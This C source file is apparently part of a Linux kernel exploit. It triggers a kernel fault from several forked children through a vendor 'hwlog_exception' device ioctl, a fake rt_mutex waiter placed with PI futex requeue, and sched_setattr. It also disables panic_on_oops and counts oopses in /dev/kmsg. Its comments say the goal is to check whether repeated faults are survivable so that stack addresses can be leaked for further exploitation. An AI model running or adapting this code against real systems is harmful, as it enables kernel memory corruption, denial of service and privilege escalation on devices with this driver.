/* Can one boot survive SEVERAL independent OOPSes from different tasks?
 *
 * This decides whether "leak one stack address per faulting child and search a
 * small window" is affordable.  Each fault kills its task (confirmed: the kernel
 * do_exit()s it with preempt_count 3), so the question is whether the *system*
 * keeps working afterwards, given that the dead task leaves an unhooked
 * rt_mutex walk behind and eventually trips RCU stalls.
 *
 * The tool forks N children in sequence; each runs the proven fault path
 * (fake waiter + wild ->lock + sched_setattr).  After each one the parent
 * reports that it is still alive, and finally scans /dev/kmsg for how many
 * distinct "Process exploit (pid: ...)" lines appeared.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/sysmacros.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

#define EREC_WRITE_EVENT 0xad01
#define WAITER_OFF       0x380

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_go, g_did_ioctl;
static int g_fd = -1;
static unsigned char g_buf[1288] __attribute__((aligned(64)));
static uint64_t g_lock_val;

static void *thread_owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);

    while (!g_go) __asm__ __volatile__("yield" ::: "memory");
    ioctl(g_fd, EREC_WRITE_EVENT, g_buf);
    g_did_ioctl = 1;
    for (;;) __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}

static void fault_once(uint64_t lock_val)
{
    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;
    g_lock_val = lock_val;

    FILE *f = fopen("/proc/misc", "r");
    int minor = -1;
    if (f) { char l[256]; while (fgets(l, sizeof l, f))
             if (strstr(l, "hwlog_exception")) sscanf(l, "%d", &minor); fclose(f); }
    if (minor < 0) _exit(3);
    mknod("/tmp/hwlog_exc", S_IFCHR|0666, makedev(10, minor));
    g_fd = open("/tmp/hwlog_exc", O_RDWR);
    if (g_fd < 0) _exit(4);

    memset(g_buf, 0, sizeof g_buf);
    uint64_t *w = (uint64_t *)(g_buf + WAITER_OFF);
    w[0x38/8] = g_lock_val;
    *(uint32_t *)((char *)w + 0x40) = 139;

    pthread_t t, o;
    pthread_create(&o, NULL, thread_owner, NULL);
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    usleep(40000);
    futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);

    g_go = 1;
    for (int i = 0; i < 600 && !g_did_ioctl; i++) usleep(5000);

    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    syscall(__NR_sched_setattr, g_tid, &a, 0);
    for (;;) pause();
}

static int count_faults(void)
{
    int fd = open("/dev/kmsg", O_RDONLY | O_NONBLOCK);
    if (fd < 0) return -1;
    char b[8192];
    int n = 0, eagain = 0;
    for (int i = 0; i < 400000 && eagain < 4000; i++) {
        ssize_t r = read(fd, b, sizeof b - 1);
        if (r <= 0) { if (errno == EAGAIN) { eagain++; usleep(200); continue; } break; }
        eagain = 0;
        b[r] = 0;
        if (strstr(b, "Unable to handle kernel") || strstr(b, "Internal error: Oops"))
            n++;
    }
    close(fd);
    return n;
}

static void wr(const char *p, const char *v)
{
    int fd = open(p, O_WRONLY);
    if (fd >= 0) { write(fd, v, strlen(v)); close(fd); }
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc > 1 && !strcmp(argv[1], "fault")) {
        fault_once(0xdead0000dead0000ull);
        return 0;
    }
    int rounds = (argc > 1) ? atoi(argv[1]) : 3;

    wr("/proc/sys/kernel/panic_on_oops", "0\n");
    printf("[mo] panic_on_oops=0 rounds=%d\n", rounds);
    fflush(stdout);

    for (int i = 0; i < rounds; i++) {
        pid_t c = fork();
        if (c == 0) {
            /* Call the fault path directly: execl("/exploit") would just re-run
             * this same binary and recurse. */
            fault_once(0xdead0000dead0000ull);
            _exit(0);
        }
        /* The child will not exit by itself; wait a bounded time then give up. */
        for (int w = 0; w < 30; w++) {
            int st = 0;
            if (waitpid(c, &st, WNOHANG) == c) break;
            usleep(50000);
        }
        kill(c, SIGKILL);
        int st = 0;
        waitpid(c, &st, 0);
        usleep(200000);
        printf("[mo] after round %d: parent alive, faults in log = %d\n",
               i + 1, count_faults());
        fflush(stdout);
    }
    printf("[mo] DONE - parent survived %d fault rounds\n", rounds);
    return 0;
}
